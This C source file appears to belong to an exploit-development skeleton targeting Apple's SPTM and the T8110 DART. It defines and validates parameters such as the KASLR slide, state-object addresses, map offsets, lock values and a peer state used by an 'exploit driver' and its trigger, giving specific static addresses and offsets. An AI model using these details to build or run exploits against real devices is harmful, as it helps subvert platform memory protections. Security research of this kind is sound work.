#include "sptm_fill.h"

#include <string.h>

static const sptm_fill_desc sptm_fill_descs[SPTM_FILL_COUNT] = {
    [SPTM_FILL_SPTM_SLIDE] = {
        .name = "SPTM_SLIDE",
        .derivation =
            "SPTM image KASLR slide. No derivation exists in this skeleton. "
            "Must come from a future device-validated SPTM KASLR leak. The "
            "supplied images have static __TEXT base 0xfffffff027004000 and "
            "static GAPF map global VA 0xfffffff027101380. Compute runtime "
            "global = 0xfffffff027101380 + slide; require a page-aligned "
            "slide and a canonical result. Do not guess the slide or default "
            "it to zero.",
        .required_for_read = true,
        .required_for_lock_write = true,
        .required_for_exploit = true
    },
    [SPTM_FILL_STATE_VA] = {
        .name = "STATE_VA",
        .derivation =
            "Absolute runtime VA of the SPTM state object for the target "
            "T8110 DART instance. There is no static derivation: the code "
            "keeps the state in x19 but never exposes its value. It must come "
            "from a future validated SPTM leak/adapter. Require nonzero, "
            "canonical high-half VA, 8-byte aligned. The static offsets "
            "state+0xbf7 and state+0xc16 are known; the base is not.",
        .required_for_read = true,
        .required_for_lock_write = true,
        .required_for_exploit = true
    },
    [SPTM_FILL_MAP_PTR] = {
        .name = "MAP_PTR",
        .derivation =
            "Read 8 bytes with kread64 at runtime_global = "
            "0xfffffff027101380 + slide (equivalently static_image_base + "
            "slide + 0xfd380). The file value at static VA 0xfffffff027101380 "
            "is zero, so it must not be used as a pointer. Require the read "
            "value to be nonzero, canonical high-half VA, and 8-byte aligned. "
            "The probe verifies the FILL value equals this read before using "
            "it.",
        .required_for_read = true,
        .required_for_lock_write = true,
        .required_for_exploit = true
    },
    [SPTM_FILL_MAP_INDEX] = {
        .name = "MAP_INDEX",
        .derivation =
            "Read one byte with sptm_read8 at state_va + 0xc16 (ldrb in the "
            "static SPTM code). Treat as unsigned index in 0..255. The probe "
            "verifies the FILL value equals this byte, then requires index < "
            "entry_max read at map_ptr + index*entry_stride + 0xc. Never "
            "default an unset index to zero.",
        .required_for_read = true,
        .required_for_lock_write = true,
        .required_for_exploit = true
    },
    [SPTM_FILL_S3_6_C15_C8_0_NONCE] = {
        .name = "S3_6_C15_C8_0_NONCE",
        .derivation =
            "Value of the S3_6_C15_C8_0 system register for the SPTM/EL2 "
            "context that would execute the lock CAS. It is not readable from "
            "this host skeleton and is not needed by the read-only probe. "
            "Fill only from a future validated in-SPTM adapter if a lock-write "
            "plan is ever permitted; require nonzero.",
        .required_for_read = false,
        .required_for_lock_write = true
    },
    [SPTM_FILL_S3_6_C15_C11_1_14B8_BYTE] = {
        .name = "S3_6_C15_C11_1_14B8_BYTE",
        .derivation =
            "Byte at [S3_6_C15_C11_1 + 0x14b8] used in the lock-value "
            "derivation. Not readable from this host skeleton and not needed "
            "by the read-only probe. Fill only from a future validated in-SPTM "
            "adapter if a lock-write plan is ever permitted; valid range "
            "0..255.",
        .required_for_read = false,
        .required_for_lock_write = true
    },
    [SPTM_FILL_PEER_STATE_VA] = {
        .name = "PEER_STATE_VA",
        .derivation =
            "Absolute runtime VA of a second distinct SPTM state object "
            "whose state+0xc16 map index resolves to the exact same shared "
            "T8110 GAPF map entry as SPTM_FILL_STATE_VA. Derive only from a "
            "validated live AppleT8110DART object graph/trace after KASLR "
            "validation. Require nonzero, canonical high-half VA, 8-byte "
            "alignment, readable room through +0xc17, and peer_va != "
            "target_state_va. The exploit driver re-reads both indexes and "
            "requires equal computed entry addresses; a disjoint entry is "
            "rejected before any trigger. Not used by the read-only probe.",
        .required_for_exploit = true
    },
    [SPTM_FILL_PEER_MAP_INDEX] = {
        .name = "PEER_MAP_INDEX",
        .derivation =
            "Read one byte at peer_state_va + 0xc16 with sptm_read8 using the "
            "validated KRW callback. Treat as unsigned 0..255. The exploit "
            "driver cross-checks this bound value against the peer state "
            "byte and requires map_ptr + target_index*0x10 == map_ptr + "
            "peer_index*0x10. A mismatched index is a disjoint-entry "
            "falsifier and aborts before trigger validation. Not used by the "
            "read-only probe.",
        .required_for_exploit = true
    },
    [SPTM_FILL_GLOBAL_GATE_BYTE] = {
        .name = "GLOBAL_GATE_BYTE",
        .derivation =
            "Read one byte at runtime static_image_base + 0xfd369 (static VA "
            "0xfffffff027101369 + slide) with sptm_read8. Derive first from "
            "live map-init execution and SecureDT dart-clock-protection "
            "parsing, then cross-check the runtime read against this bound "
            "byte. File zero is not a runtime value. Structurally valid is "
            "0..255; the exploit driver requires bit0 == 1 (the normal gate "
            "path) and returns SPTM_UNSUPPORTED when bit0 is clear. Not used "
            "by the read-only probe.",
        .required_for_exploit = true
    },
    [SPTM_FILL_GLOBAL_COMPLETION_BYTE] = {
        .name = "GLOBAL_COMPLETION_BYTE",
        .derivation =
            "Read one byte at runtime static_image_base + 0xfd379 (static VA "
            "0xfffffff027101379 + slide) with sptm_read8. Derive from the "
            "live dart-ps-wr-dis-entries parse/copy completion and validate "
            "against the global gate and GAPF count consistency checks, then "
            "cross-check the exact runtime byte. File zero is not a runtime "
            "value. Structurally valid is 0..255; the exploit driver rejects "
            "value 1 because that selects the alternate per-instance path "
            "which takes the global CAS lock at +0x378. Not used by the "
            "read-only probe.",
        .required_for_exploit = true
    },
    [SPTM_FILL_TARGET_STATE_GATE] = {
        .name = "TARGET_STATE_GATE",
        .derivation =
            "Read one byte at target_state_va + 0xc10 with sptm_read8. Derive "
            "from live bootstrap-instance configuration of the target state "
            "and record the observed byte. Structurally valid is 0..255; the "
            "exploit driver cross-checks exact equality with the runtime read "
            "and requires bit0 == 1 before trigger validation. Bit0 clear is "
            "the benign-skip falsifier F1 and returns SPTM_UNSUPPORTED. Not "
            "used by the read-only probe.",
        .required_for_exploit = true
    },
    [SPTM_FILL_PEER_STATE_GATE] = {
        .name = "PEER_STATE_GATE",
        .derivation =
            "Read one byte at peer_state_va + 0xc10 with sptm_read8. Derive "
            "from live bootstrap-instance configuration of the peer state and "
            "record the observed byte. Structurally valid is 0..255; the "
            "exploit driver cross-checks exact equality with the runtime read "
            "and requires bit0 == 1 before trigger validation. Bit0 clear is "
            "the benign-skip falsifier F1 and returns SPTM_UNSUPPORTED. Not "
            "used by the read-only probe.",
        .required_for_exploit = true
    }
};

void sptm_fill_config_init(sptm_fill_config *config)
{
    if (config == NULL) {
        return;
    }
    memset(config, 0, sizeof(*config));
    config->mode = SPTM_MODE_PRODUCTION;
}

void sptm_fill_config_init_test(sptm_fill_config *config)
{
    if (config == NULL) {
        return;
    }
    sptm_fill_config_init(config);
    config->mode = SPTM_MODE_TEST_SYNTHETIC;
}

sptm_status_t sptm_fill_set(sptm_fill_config *config, sptm_fill_id id,
                            uint64_t value)
{
    if (config == NULL || (uint32_t)id >= (uint32_t)SPTM_FILL_COUNT) {
        return SPTM_INVALID;
    }
    config->fields[id].value = value;
    config->fields[id].state = SPTM_FIELD_SET;
    return SPTM_OK;
}

sptm_status_t sptm_fill_set_synthetic(sptm_fill_config *config,
                                      sptm_fill_id id, uint64_t value)
{
    if (config == NULL || (uint32_t)id >= (uint32_t)SPTM_FILL_COUNT) {
        return SPTM_INVALID;
    }
    if (config->mode != SPTM_MODE_TEST_SYNTHETIC) {
        return SPTM_SYNTHETIC_FORBIDDEN;
    }
    config->fields[id].value = value;
    config->fields[id].state = SPTM_FIELD_SYNTHETIC;
    return SPTM_OK;
}

void sptm_fill_clear(sptm_fill_config *config, sptm_fill_id id)
{
    if (config == NULL || (uint32_t)id >= (uint32_t)SPTM_FILL_COUNT) {
        return;
    }
    config->fields[id].value = 0;
    config->fields[id].state = SPTM_FIELD_UNSET;
}

static bool sptm_fill_value_valid(sptm_fill_id id, uint64_t value)
{
    switch (id) {
    case SPTM_FILL_SPTM_SLIDE:
        return sptm_is_aligned(value, UINT64_C(0x1000));
    case SPTM_FILL_STATE_VA:
        return sptm_is_kernel_va(value) &&
               sptm_is_aligned(value, SPTM_KRW_ALIGNMENT);
    case SPTM_FILL_MAP_PTR:
        return sptm_is_kernel_va(value) &&
               sptm_is_aligned(value, SPTM_KRW_ALIGNMENT);
    case SPTM_FILL_MAP_INDEX:
        return value <= (uint64_t)SPTM_MAP_INDEX_MAX;
    case SPTM_FILL_S3_6_C15_C8_0_NONCE:
        return value != 0;
    case SPTM_FILL_S3_6_C15_C11_1_14B8_BYTE:
        return value <= UINT64_C(0xff);
    case SPTM_FILL_PEER_STATE_VA:
        return sptm_is_kernel_va(value) &&
               sptm_is_aligned(value, SPTM_KRW_ALIGNMENT);
    case SPTM_FILL_PEER_MAP_INDEX:
        return value <= (uint64_t)SPTM_MAP_INDEX_MAX;
    case SPTM_FILL_GLOBAL_GATE_BYTE:
    case SPTM_FILL_GLOBAL_COMPLETION_BYTE:
    case SPTM_FILL_TARGET_STATE_GATE:
    case SPTM_FILL_PEER_STATE_GATE:
        return value <= UINT64_C(0xff);
    default:
        return false;
    }
}

sptm_status_t sptm_fill_validate(const sptm_fill_config *config,
                                 uint32_t required_mask,
                                 sptm_fill_report *report)
{
    sptm_fill_report local;
    uint32_t i;
    bool production_synthetic;
    sptm_status_t status;

    memset(&local, 0, sizeof(local));
    local.first_bad = SPTM_FILL_COUNT;
    if (report != NULL) {
        memset(report, 0, sizeof(*report));
        report->first_bad = SPTM_FILL_COUNT;
    }
    if (config == NULL) {
        return SPTM_INVALID;
    }
    if (config->mode != SPTM_MODE_PRODUCTION &&
        config->mode != SPTM_MODE_TEST_SYNTHETIC) {
        return SPTM_INVALID;
    }

    for (i = 0; i < (uint32_t)SPTM_FILL_COUNT; ++i) {
        const sptm_fill_field *field = &config->fields[i];
        uint32_t bit = SPTM_FILL_BIT(i);
        bool required = (required_mask & bit) != 0;

        if (field->state == SPTM_FIELD_UNSET) {
            if (required) {
                local.missing_mask |= bit;
            }
            continue;
        }
        if (field->state == SPTM_FIELD_SYNTHETIC) {
            local.synthetic_mask |= bit;
        } else if (field->state != SPTM_FIELD_SET) {
            local.invalid_mask |= bit;
        }
        if (!sptm_fill_value_valid((sptm_fill_id)i, field->value)) {
            local.invalid_mask |= bit;
        }
    }

    production_synthetic =
        (config->mode == SPTM_MODE_PRODUCTION) &&
        (local.synthetic_mask != 0);

    for (i = 0; i < (uint32_t)SPTM_FILL_COUNT; ++i) {
        uint32_t bit = SPTM_FILL_BIT(i);
        bool bad = (local.missing_mask & bit) != 0 ||
                   (local.invalid_mask & bit) != 0 ||
                   (production_synthetic && (local.synthetic_mask & bit) != 0);
        if (bad) {
            local.first_bad = (sptm_fill_id)i;
            break;
        }
    }

    if (production_synthetic) {
        status = SPTM_SYNTHETIC_FORBIDDEN;
    } else if (local.missing_mask != 0) {
        status = SPTM_FILL_UNSET;
    } else if (local.invalid_mask != 0) {
        status = SPTM_INVALID;
    } else {
        status = SPTM_OK;
    }

    if (report != NULL) {
        *report = local;
    }
    return status;
}

const sptm_fill_desc *sptm_fill_descriptor(sptm_fill_id id)
{
    if ((uint32_t)id >= (uint32_t)SPTM_FILL_COUNT) {
        return NULL;
    }
    return &sptm_fill_descs[id];
}
